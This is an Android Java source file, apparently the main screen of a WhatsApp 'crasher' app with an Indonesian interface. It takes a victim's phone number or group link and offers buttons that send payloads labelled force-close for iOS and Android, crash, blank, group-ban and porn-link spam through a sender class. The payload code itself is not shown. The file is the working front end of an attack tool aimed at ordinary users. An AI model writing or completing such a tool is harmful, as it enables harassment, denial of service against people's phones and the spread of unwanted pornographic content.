package com.itach.crasher;

import android.app.Activity;
import android.os.Bundle;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Toast;

public class MainActivity extends Activity {
    private EditText etNumber, etLink;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(32, 32, 32, 32);

        etNumber = new EditText(this);
        etNumber.setHint("Nomor target (628xxx)");
        ll.addView(etNumber);

        etLink = new EditText(this);
        etLink.setHint("Link grup");
        ll.addView(etLink);

        String[] names = {
            "DELAY INVISIBLE", "DELAY VISIBLE", "FC IOS", "FC ANDROID ORI/BISNIS",
            "CRASH CLICK", "SPAM MBOKEP", "BLANK", "BANNED GRUB", "BUG GRUB"
        };
        for (String name : names) {
            Button btn = new Button(this);
            btn.setText(name);
            btn.setOnClickListener(v -> fire(name));
            ll.addView(btn);
        }

        ScrollView sv = new ScrollView(this);
        sv.addView(ll);
        setContentView(sv);
    }

    private void fire(String feature) {
        String num = etNumber.getText().toString().trim();
        String link = etLink.getText().toString().trim();
        String payload;
        boolean toGroup = feature.contains("GRUB");

        switch (feature) {
            case "DELAY INVISIBLE":       payload = Payloads.delayInvisible(); break;
            case "DELAY VISIBLE":         payload = Payloads.delayVisible(); break;
            case "FC IOS":                payload = Payloads.fcIos(); break;
            case "FC ANDROID ORI/BISNIS": payload = Payloads.fcAndroid(); break;
            case "CRASH CLICK":           payload = Payloads.crashClick(); break;
            case "SPAM MBOKEP":           payload = Payloads.spamMbokep("https://contoh-link-mbokep.com"); break;
            case "BLANK":                 payload = Payloads.blank(); break;
            case "BANNED GRUB":           payload = Payloads.bannedGrub(); break;
            case "BUG GRUB":              payload = Payloads.bugGrub(); break;
            default: return;
        }

        if (toGroup) {
            if (link.isEmpty()) { Toast.makeText(this, "Isi link grup dulu", Toast.LENGTH_SHORT).show(); return; }
            WaSender.sendToGroup(this, link, payload);
        } else {
            if (num.isEmpty()) { Toast.makeText(this, "Isi nomor dulu", Toast.LENGTH_SHORT).show(); return; }
            WaSender.sendToNumber(this, num, payload);
        }
    }
}
